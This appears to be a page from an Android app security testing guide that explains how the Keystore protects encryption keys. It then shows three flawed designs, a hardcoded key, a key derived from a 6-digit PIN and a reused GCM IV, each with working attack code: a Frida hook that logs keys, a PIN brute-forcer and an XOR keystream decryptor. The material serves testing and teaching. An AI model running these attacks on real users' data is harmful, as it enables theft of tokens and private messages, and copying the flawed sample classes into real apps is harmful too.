---
title: "Cryptography and Keystore"
---

## Overview

Let's say that the app `com.example.victim` receives a session token after the login. It's the string that the app sends to the server with every request to prove who the user is. The app wants to save it on the device, so the user doesn't have to log in every time.

If the app saves the token as it is, whoever can read the files of the app can use it. So the app encrypts it, and to do this it needs a **key**: a secret value used to encrypt the data and to decrypt it later.

**The Problem**

Where does the app save the key? If it's in a file next to the token, whoever reads the files finds both and can decrypt everything.

**The Solution With the Android Keystore**

The [Android Keystore](https://developer.android.com/privacy-and-security/keystore) is a system service that creates the keys, keeps them and uses them in place of the apps:

* The app asks to create a key with the name `token_key`. The Keystore creates it and keeps it.
* The app sends the token and asks to encrypt it with `token_key`. The Keystore returns the encrypted token.
* The app sends the encrypted token and asks to decrypt it with `token_key`. The Keystore returns the original token.

The app never receives the key. It only knows its name, and it can ask the Keystore to use it. An app can't use the keys of another app.

The Keystore keeps only the keys, not the data: the encrypted token is saved by the app in its own files.

On most devices the keys are protected in hardware by the TEE (an isolated area of the main processor) or by StrongBox (a dedicated security chip).

Now let's see the code for each step.

### Step 1: Create the key

The app does this only once, for example after the first login:

```java
// 1. Who creates the key
KeyGenerator generator = KeyGenerator.getInstance("AES", "AndroidKeyStore");

// 2. How the key must be
KeyGenParameterSpec spec = new KeyGenParameterSpec.Builder("token_key",
        KeyProperties.PURPOSE_ENCRYPT | KeyProperties.PURPOSE_DECRYPT)
        .setBlockModes(KeyProperties.BLOCK_MODE_GCM)
        .setEncryptionPaddings(KeyProperties.ENCRYPTION_PADDING_NONE)
        .build();
generator.init(spec);

// 3. Create it
generator.generateKey();
```

In the first line:

* `KeyGenerator` is the Java class that creates keys.
* `"AES"` is the encryption algorithm. It uses the same key to encrypt and to decrypt.
* `"AndroidKeyStore"` says who does the work. This is the most important value: without it, the key is created in the memory of the app, and the app can read it.

`KeyGenParameterSpec` describes the key that the Keystore must create:

* `"token_key"` is the name of the key, called alias. The app uses it to find the key later.
* `PURPOSE_ENCRYPT | PURPOSE_DECRYPT` says what the key can be used for. The `|` symbol combines the two options.
* `BLOCK_MODE_GCM` is the way AES works on the data. AES encrypts blocks of 16 bytes, and the mode decides how to handle longer data. GCM also detects if the encrypted data has been modified.
* `ENCRYPTION_PADDING_NONE` means that no bytes are added to the data. Some modes need to fill the last block, GCM doesn't.

The Keystore applies these rules every time the key is used. For example, if the key is created only with `PURPOSE_ENCRYPT`, the Keystore refuses to decrypt.

The key stays in the Keystore when the app is closed, and it's deleted when the app is uninstalled. If the app creates another key with the same name, the old one is replaced and the data encrypted with it can't be decrypted anymore.

### Step 2: Encrypt the token

```java
// 1. Find the key by its name
KeyStore keyStore = KeyStore.getInstance("AndroidKeyStore");
keyStore.load(null);
SecretKey key = (SecretKey) keyStore.getKey("token_key", null);

// 2. Encrypt the token
Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
cipher.init(Cipher.ENCRYPT_MODE, key);
byte[] encryptedToken = cipher.doFinal(token.getBytes(StandardCharsets.UTF_8));
byte[] iv = cipher.getIV();

// 3. Save the result in the files of the app
getSharedPreferences("login", MODE_PRIVATE).edit()
        .putString("token", Base64.encodeToString(encryptedToken, Base64.NO_WRAP))
        .putString("iv", Base64.encodeToString(iv, Base64.NO_WRAP))
        .apply();
```

First, the app asks for the key:

* `load(null)` must always be called before using the `KeyStore` object. There is nothing to load from a file, so the value is `null`.
* `getKey("token_key", null)` finds the key by its name. The second parameter is a password, which is not used here.

Even if the variable is called `key`, it doesn't contain the key. It's only a reference to the key in the Keystore: if we call `key.getEncoded()`, which normally returns the bytes of a key, we get `null`.

Then `Cipher`, the Java class that encrypts and decrypts, does the work:

* `"AES/GCM/NoPadding"` are the same algorithm, mode and padding chosen when the key was created.
* `init()` prepares the operation: here we want to encrypt with this key.
* `doFinal()` performs it. The app sends the token to the Keystore and receives the encrypted token.

The `iv` (initialization vector) is a value that changes at every encryption, so the same token encrypted twice gives two different results. `generateKey()` creates only the key: the IV is generated later by the Keystore, when the app calls `init()` to encrypt. So there is one key, but a different IV for each encryption. The IV is not a secret, but we need the same value to decrypt, so the app saves it with the encrypted token.

### Step 3: Decrypt the token

The next time the app starts, it reads the two values and asks for the opposite operation:

```java
SharedPreferences prefs = getSharedPreferences("login", MODE_PRIVATE);
byte[] encryptedToken = Base64.decode(prefs.getString("token", ""), Base64.NO_WRAP);
byte[] iv = Base64.decode(prefs.getString("iv", ""), Base64.NO_WRAP);

KeyStore keyStore = KeyStore.getInstance("AndroidKeyStore");
keyStore.load(null);
SecretKey key = (SecretKey) keyStore.getKey("token_key", null);

Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
cipher.init(Cipher.DECRYPT_MODE, key, new GCMParameterSpec(128, iv));
String token = new String(cipher.doFinal(encryptedToken), StandardCharsets.UTF_8);
```

The code is almost the same. The differences are `DECRYPT_MODE` and `GCMParameterSpec`, which contains the saved `iv` and the number `128`: the length in bits of the tag, the value that GCM adds to the encrypted data to detect changes.

To decrypt, the app must use the same IV that was used to encrypt that data. This is not a problem: the IV must change only when the app encrypts something new.

### What the Keystore protects

If someone copies the files of the app, they get only the encrypted token and the `iv`. The key is not there, so they can't decrypt the token on another device.

However, the Keystore answers every request that comes from the app. So an attacker with root, or who can run code inside the app (e.g. with Frida), may not be able to take the key but can still use it. This is why, when we look at an app, there are two questions: **where does the key come from, and who can use it?**

---

## Vulnerabilities

In the following cases the data is encrypted, but we can still read it. In the first two the app doesn't use the Keystore, so we can get the key. In the third the key is in the Keystore, but the app uses it in the wrong way. In all of them we need the files of the app, for example from a rooted device, from a backup or through another vulnerability that lets us read them.

To find the code that creates the keys and the IVs:

```sh
grep -rnE "SecretKeySpec|PBEKeySpec|GCMParameterSpec|IvParameterSpec|setRandomizedEncryptionRequired" .
```

### The key is in the code

Let's say that the app `com.example.victim` encrypts the token with the following class:

```java
public class TokenStorage {
    private static final String KEY = "k7Pq2vX9sLm4Rt8w";

    static void save(Context context, String token) throws GeneralSecurityException {
        SecretKey key = new SecretKeySpec(KEY.getBytes(StandardCharsets.UTF_8), "AES");
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, key);
        byte[] encryptedToken = cipher.doFinal(token.getBytes(StandardCharsets.UTF_8));

        context.getSharedPreferences("login", Context.MODE_PRIVATE).edit()
                .putString("token", Base64.encodeToString(encryptedToken, Base64.NO_WRAP))
                .putString("iv", Base64.encodeToString(cipher.getIV(), Base64.NO_WRAP))
                .commit();
    }
}
```

The key line is the one with `SecretKeySpec`: this class creates a key from bytes that the app already has. The Keystore is not used: there is no `"AndroidKeyStore"` in the code, and the encryption is done in the memory of the app. Here the bytes are a string in the code, so the key is in the APK and it's the same for all the users.

We open the APK with jadx, copy the key and decrypt the values found in `shared_prefs/login.xml`:

```python
import base64
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

key = b"k7Pq2vX9sLm4Rt8w"
token = base64.b64decode("<token>")
iv = base64.b64decode("<iv>")

print(AESGCM(key).decrypt(iv, token, None).decode())
```

Sometimes the key is not so easy to read, because it's built from several pieces or it comes from a native library. However, the app must have the complete key when it creates the `SecretKeySpec`, so we can print it with Frida:

```javascript
Java.perform(() => {
    const SecretKeySpec = Java.use('javax.crypto.spec.SecretKeySpec');

    SecretKeySpec.$init.overload('[B', 'java.lang.String').implementation = function (key, algorithm) {
        const hex = Array.from(key).map((b) => (b & 0xff).toString(16).padStart(2, '0')).join('');
        console.log('[*] ' + algorithm + ' key: ' + hex);
        return this.$init(key, algorithm);
    };
});
```

```sh
frida -U -f com.example.victim -l key.js
```

We can do this on our own device: if the key is the same for all the users, it also decrypts the files of the victim.

### The key comes from a short PIN

Now let's say that the app doesn't save the key. The Keystore is not used here either: the app asks the user for a 6-digit PIN and calculates the key from it:

```java
public class PinStorage {
    static void save(Context context, String pin, String token) throws GeneralSecurityException {
        byte[] salt = new byte[16];
        new SecureRandom().nextBytes(salt);

        PBEKeySpec spec = new PBEKeySpec(pin.toCharArray(), salt, 10000, 256);
        byte[] keyBytes = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256").generateSecret(spec).getEncoded();
        SecretKey key = new SecretKeySpec(keyBytes, "AES");

        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, key);
        byte[] encryptedToken = cipher.doFinal(token.getBytes(StandardCharsets.UTF_8));

        context.getSharedPreferences("login", Context.MODE_PRIVATE).edit()
                .putString("token", Base64.encodeToString(encryptedToken, Base64.NO_WRAP))
                .putString("iv", Base64.encodeToString(cipher.getIV(), Base64.NO_WRAP))
                .putString("salt", Base64.encodeToString(salt, Base64.NO_WRAP))
                .commit();
    }
}
```

`PBKDF2` is a function that calculates a key from a password. It receives the PIN, the `salt` (a random value, different for each user, saved with the data) and the number of iterations, here `10000`, which makes each calculation slower. The same values always give the same key, so when the user enters the PIN again the app gets the key back.

The key is 256 bits long, but it depends only on the PIN, and a 6-digit PIN has only 1,000,000 possible values. The salt and the iterations are not secret: the first is in the file, the second is in the code. So we can try all the PINs on our computer. GCM tells us when we find the right one, because with a wrong key the decryption fails.

```python
import base64
import hashlib
from multiprocessing import Pool
from cryptography.exceptions import InvalidTag
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

token = base64.b64decode("<token>")
iv = base64.b64decode("<iv>")
salt = base64.b64decode("<salt>")

def try_pin(number):
    pin = f"{number:06d}"
    key = hashlib.pbkdf2_hmac("sha256", pin.encode(), salt, 10000, 32)
    try:
        return pin, AESGCM(key).decrypt(iv, token, None).decode()
    except InvalidTag:
        return None

if __name__ == "__main__":
    with Pool() as pool:
        for result in pool.imap_unordered(try_pin, range(1000000), chunksize=500):
            if result:
                print(result)
                break
```

A computer with 16 cores tries all the PINs in about 5 minutes. A limit on the number of attempts in the app doesn't stop us, because we never use the app.

When you find `PBEKeySpec`, look at where the first parameter comes from and count how many values it can have. The attack works with a PIN, but not with a long random password.

### The IV is always the same

This time the app encrypts the messages of the user with a key of the Keystore:

```java
public class MessageStorage {
    static void createKey() throws GeneralSecurityException {
        KeyGenerator generator = KeyGenerator.getInstance("AES", "AndroidKeyStore");
        generator.init(new KeyGenParameterSpec.Builder("message_key",
                KeyProperties.PURPOSE_ENCRYPT | KeyProperties.PURPOSE_DECRYPT)
                .setBlockModes(KeyProperties.BLOCK_MODE_GCM)
                .setEncryptionPaddings(KeyProperties.ENCRYPTION_PADDING_NONE)
                .setRandomizedEncryptionRequired(false)
                .build());
        generator.generateKey();
    }

    static void save(Context context, String id, String message) throws GeneralSecurityException, IOException {
        KeyStore keyStore = KeyStore.getInstance("AndroidKeyStore");
        keyStore.load(null);

        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, keyStore.getKey("message_key", null), new GCMParameterSpec(128, new byte[12]));
        byte[] encryptedMessage = cipher.doFinal(message.getBytes(StandardCharsets.UTF_8));

        context.getSharedPreferences("messages", Context.MODE_PRIVATE).edit()
                .putString(id, Base64.encodeToString(encryptedMessage, Base64.NO_WRAP))
                .commit();
    }
}
```

The key can't be read, but the problem is `new byte[12]`: the IV is always made of 12 zeros. Normally the Keystore generates the IV and refuses one chosen by the app, but `setRandomizedEncryptionRequired(false)` disables this check.

To understand why it's a problem, we have to look at how GCM works. From the key and the IV, it generates a sequence of bytes called keystream. Then it combines the message with the keystream using XOR, an operation that we can undo by repeating it:

```
message XOR keystream = encrypted message
encrypted message XOR message = keystream
```

With the same key and the same IV, the keystream is the same for all the messages. So if we know the content of one message, we can calculate the keystream and use it to decrypt the others. In a chat this is easy: we send a message to the victim, so we know its content.

```python
import base64

known_message = b"<the message that we sent>"
known_encrypted = base64.b64decode("<our message, encrypted>")
other_encrypted = base64.b64decode("<another message, encrypted>")

keystream = bytes(a ^ b for a, b in zip(known_encrypted, known_message))
print(bytes(a ^ b for a, b in zip(other_encrypted[:-16], keystream)))  # the last 16 bytes are the tag
```

We never use the key, so it doesn't matter that it's in the Keystore. We can decrypt as many bytes as the length of the message that we know, so it's better to send a long one.

> **Note**: the problem is not that the IV is made of zeros, but that it's the same for more than one message. An IV that looks random, like `8f3ac1907be2...`, has the same problem if the app uses it again to encrypt with the same key. So check whether the IV changes at every encryption. It doesn't change if it's written in the code, or if it's calculated from a value that is always the same, like the user ID.
